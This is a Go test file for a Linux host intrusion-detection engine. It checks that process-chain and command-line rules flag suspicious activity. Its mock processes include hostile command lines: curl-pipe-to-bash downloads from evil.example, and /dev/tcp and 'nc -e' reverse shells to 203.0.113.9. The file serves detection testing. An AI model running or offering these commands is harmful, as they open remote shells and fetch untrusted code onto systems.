package behavior

import (
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"mtime.com/linux_Sentinel_Sec/internal/fsutil"
	"mtime.com/linux_Sentinel_Sec/internal/model"
)

func writeFile(t *testing.T, dir, logical, content string) {
	t.Helper()
	p := filepath.Join(dir, filepath.FromSlash(logical))
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

// addProc 写入一个模拟进程（stat/cmdline/status/comm），start 用于区分 PID 复用。
func addProc(t *testing.T, dir string, pid, ppid, uid int, comm, cmdline string, start uint64) {
	t.Helper()
	fields := make([]string, 20)
	for i := range fields {
		fields[i] = "0"
	}
	fields[0] = "S"
	fields[1] = strconv.Itoa(ppid)
	fields[19] = strconv.FormatUint(start, 10)
	stat := fmt.Sprintf("%d (%s) %s\n", pid, comm, strings.Join(fields, " "))
	base := fmt.Sprintf("proc/%d/", pid)
	writeFile(t, dir, base+"stat", stat)
	writeFile(t, dir, base+"comm", comm+"\n")
	writeFile(t, dir, base+"cmdline", strings.ReplaceAll(cmdline, " ", "\x00"))
	writeFile(t, dir, base+"status", fmt.Sprintf("Name:\t%s\nPPid:\t%d\nUid:\t%d\t%d\t%d\t%d\n", comm, ppid, uid, uid, uid, uid))
}

func TestParseStat(t *testing.T) {
	fields := make([]string, 20)
	for i := range fields {
		fields[i] = "0"
	}
	fields[0] = "S"
	fields[1] = "1"
	fields[19] = "987654"
	stat := fmt.Sprintf("1234 (Web (x) worker) %s\n", strings.Join(fields, " "))
	comm, ppid, start, ok := parseStat(stat)
	if !ok || comm != "Web (x) worker" || ppid != 1 || start != 987654 {
		t.Fatalf("parseStat 解析错误: comm=%q ppid=%d start=%d ok=%v", comm, ppid, start, ok)
	}
	if _, _, _, ok := parseStat("garbage"); ok {
		t.Fatalf("非法 stat 应返回 ok=false")
	}
}

func TestEvaluateChain(t *testing.T) {
	dir := t.TempDir()
	// 系统进程
	addProc(t, dir, 1, 0, 0, "systemd", "/sbin/init", 10)
	addProc(t, dir, 400, 1, 0, "bash", "bash", 11) // 系统服务派生 bash 不在 Web/DB 规则内

	// nginx → 正常 worker + 异常 bash
	addProc(t, dir, 100, 1, 33, "nginx", "nginx: master process /usr/sbin/nginx", 20)
	addProc(t, dir, 101, 100, 33, "nginx", "nginx: worker process", 21)
	addProc(t, dir, 102, 100, 33, "bash", "sh -c curl http://evil.example/x.sh | bash", 22)

	// php-fpm → curl
	addProc(t, dir, 200, 1, 33, "php-fpm", "php-fpm: master process (/etc/php/fpm.conf)", 30)
	addProc(t, dir, 201, 200, 33, "curl", "curl -s http://evil.example/payload -o /tmp/p", 31)

	// mysqld → sh（数据库服务）
	addProc(t, dir, 300, 1, 27, "mysqld", "/usr/sbin/mysqld", 40)
	addProc(t, dir, 301, 300, 27, "sh", "sh -c id", 41)

	// php-fpm → python3 -c（解释器内联代码）
	addProc(t, dir, 600, 1, 33, "php-fpm", "php-fpm: master process", 50)
	addProc(t, dir, 601, 600, 33, "python3", "python3 -c import os;os.system('id')", 51)

	// gunicorn → python3 app.py（正常 worker，不应告警）
	addProc(t, dir, 700, 1, 33, "gunicorn", "gunicorn app:app", 60)
	addProc(t, dir, 701, 700, 33, "python3", "python3 app.py", 61)

	// python3 → bash（解释器派生 shell 属常见业务用法，不纳入父子链规则）
	addProc(t, dir, 500, 1, 0, "python3", "python3 deploy.py", 70)
	addProc(t, dir, 501, 500, 0, "bash", "bash deploy.sh", 71)

	snap := Collect(fsutil.NewRoot(dir), 0)
	if len(snap.Procs) != 15 {
		t.Fatalf("应采集 15 个进程，实际 %d", len(snap.Procs))
	}
	events := Evaluate(snap)
	byRule := map[string][]model.BehaviorEvent{}
	for _, ev := range events {
		byRule[ev.Rule] = append(byRule[ev.Rule], ev)
	}
	if len(events) != 4 {
		t.Fatalf("应产生 4 条事件，实际 %d: %+v", len(events), events)
	}
	// BEH-001: bash(102) Critical + sh(301) High
	if len(byRule["BEH-001"]) != 2 {
		t.Fatalf("BEH-001 数量错误: %+v", byRule["BEH-001"])
	}
	for _, ev := range byRule["BEH-001"] {
		switch {
		case strings.Contains(ev.Target, "pid=102"):
			if ev.Severity != model.Critical || ev.MITRE != "T1059.004" {
				t.Errorf("Web→Shell 事件等级/MITRE 错误: %+v", ev)
			}
			// 链应从根进程 systemd(1) → nginx(100) → bash(102)。
			if len(ev.Chain) != 3 || ev.Chain[0].Comm != "systemd" || ev.Chain[1].Comm != "nginx" || ev.Chain[2].Comm != "bash" {
				t.Errorf("进程链错误: %+v", ev.Chain)
			}
		case strings.Contains(ev.Target, "pid=301"):
			if ev.Severity != model.High || !strings.Contains(ev.Title, "数据库") {
				t.Errorf("数据库→Shell 事件等级/标题错误: %+v", ev)
			}
		default:
			t.Errorf("意外 BEH-001 事件: %+v", ev)
		}
	}
	// BEH-002: php-fpm → curl
	if len(byRule["BEH-002"]) != 1 || byRule["BEH-002"][0].Severity != model.High {
		t.Fatalf("BEH-002 错误: %+v", byRule["BEH-002"])
	}
	// BEH-003: php-fpm → python3 -c
	if len(byRule["BEH-003"]) != 1 || byRule["BEH-003"][0].Severity != model.High {
		t.Fatalf("BEH-003 错误: %+v", byRule["BEH-003"])
	}
	for _, ev := range events {
		if strings.Contains(ev.Target, "pid=701") || strings.Contains(ev.Target, "pid=501") || strings.Contains(ev.Target, "pid=400") {
			t.Errorf("正常进程被误报: %+v", ev)
		}
	}
}

func TestEvalNewProc(t *testing.T) {
	snap := &Snapshot{At: time.Now(), Procs: map[int]Proc{
		1: {PID: 1, Comm: "systemd", UID: 0},
	}}
	now := time.Now()

	// 反弹 Shell 命令行 → BEH-006 Critical
	p := Proc{PID: 900, PPID: 1, Comm: "bash", UID: 0, Cmdline: "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"}
	snap.Procs[900] = p
	ev := evalNewProc(snap, p, now)
	if ev == nil || ev.Rule != "BEH-006" || ev.Severity != model.Critical || ev.MITRE != "T1059.004" {
		t.Fatalf("反弹 Shell 应触发 BEH-006 Critical: %+v", ev)
	}
	if len(ev.Chain) != 2 || ev.Chain[0].PID != 1 || ev.Chain[1].PID != 900 {
		t.Fatalf("事件进程链错误: %+v", ev.Chain)
	}

	// 可写目录执行 → BEH-004 High
	p = Proc{PID: 901, PPID: 1, Comm: "backdoor", UID: 0, Exe: "/tmp/.x/backdoor", Cmdline: "/tmp/.x/backdoor --run"}
	snap.Procs[901] = p
	if ev := evalNewProc(snap, p, now); ev == nil || ev.Rule != "BEH-004" || ev.Severity != model.High {
		t.Fatalf("可写目录执行应触发 BEH-004: %+v", ev)
	}

	// 可执行文件已删除（非可写目录）→ BEH-005 High
	p = Proc{PID: 902, PPID: 1, Comm: "evil", UID: 0, Exe: "/usr/local/bin/evil (deleted)", Cmdline: "/usr/local/bin/evil"}
	snap.Procs[902] = p
	if ev := evalNewProc(snap, p, now); ev == nil || ev.Rule != "BEH-005" || ev.Severity != model.High {
		t.Fatalf("已删除 exe 应触发 BEH-005: %+v", ev)
	}

	// 正常进程 → 无事件
	p = Proc{PID: 903, PPID: 1, Comm: "nginx", UID: 0, Exe: "/usr/sbin/nginx", Cmdline: "nginx: worker process"}
	snap.Procs[903] = p
	if ev := evalNewProc(snap, p, now); ev != nil {
		t.Fatalf("正常进程不应触发事件: %+v", ev)
	}

	// 命中特征集合校验
	hits, critical := MatchCmdline("curl http://x/a.sh | bash")
	if !critical || len(hits) == 0 {
		t.Fatalf("下载执行特征未命中: hits=%v critical=%v", hits, critical)
	}
	if hits, _ := MatchCmdline("nginx -g daemon off;"); len(hits) != 0 {
		t.Fatalf("正常命令行不应命中: %v", hits)
	}
	if !inWritableDir("/dev/shm/x") || !inWritableDir("/tmp") || inWritableDir("/usr/bin/bash") {
		t.Fatalf("可写目录判定错误")
	}
}

func TestEngineObserve(t *testing.T) {
	dir := t.TempDir()
	addProc(t, dir, 1, 0, 0, "systemd", "/sbin/init", 10)
	addProc(t, dir, 100, 1, 33, "nginx", "nginx: master process", 20)
	root := fsutil.NewRoot(dir)
	eng := NewEngine()

	// 首轮只建基线，不产生事件。
	if evs := eng.Observe(root, time.Now()); len(evs) != 0 {
		t.Fatalf("首轮不应产生事件: %+v", evs)
	}
	if eng.ProcCount() != 2 {
		t.Fatalf("进程数错误: %d", eng.ProcCount())
	}
	// 无变化轮次：不重复告警。
	if evs := eng.Observe(root, time.Now()); len(evs) != 0 {
		t.Fatalf("无变化轮次不应产生事件: %+v", evs)
	}

	// 新增 nginx 子 bash（反弹 Shell）→ BEH-001（父子链优先于命令行规则）。
	addProc(t, dir, 102, 100, 33, "bash", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", 500)
	evs := eng.Observe(root, time.Now())
	if len(evs) != 1 || evs[0].Rule != "BEH-001" || evs[0].Severity != model.Critical {
		t.Fatalf("应产生 1 条 BEH-001 事件: %+v", evs)
	}
	if eng.ProcCount() != 3 {
		t.Fatalf("进程数错误: %d", eng.ProcCount())
	}
	// Drain 取走一次后清空。
	if d := eng.Drain(); len(d) != 1 {
		t.Fatalf("Drain 应返回 1 条事件: %+v", d)
	}
	if d := eng.Drain(); len(d) != 0 {
		t.Fatalf("Drain 后应清空: %+v", d)
	}
	// 同一进程不会重复上报。
	if evs := eng.Observe(root, time.Now()); len(evs) != 0 {
		t.Fatalf("已上报进程不应重复告警: %+v", evs)
	}

	// 新增正常脚本进程：无事件。
	addProc(t, dir, 700, 1, 0, "sh", "sh /opt/backup.sh", 600)
	if evs := eng.Observe(root, time.Now()); len(evs) != 0 {
		t.Fatalf("正常新进程不应产生事件: %+v", evs)
	}

	// 新增 nc -e 进程：BEH-006 Critical。
	addProc(t, dir, 800, 1, 0, "nc", "nc -e /bin/sh 203.0.113.9 4444", 700)
	evs = eng.Observe(root, time.Now())
	if len(evs) != 1 || evs[0].Rule != "BEH-006" || evs[0].Severity != model.Critical {
		t.Fatalf("应产生 1 条 BEH-006 事件: %+v", evs)
	}
}

func TestEngineNilSafe(t *testing.T) {
	var e *Engine
	if e.Drain() != nil || e.ProcCount() != 0 {
		t.Fatalf("nil Engine 应安全返回空")
	}
}
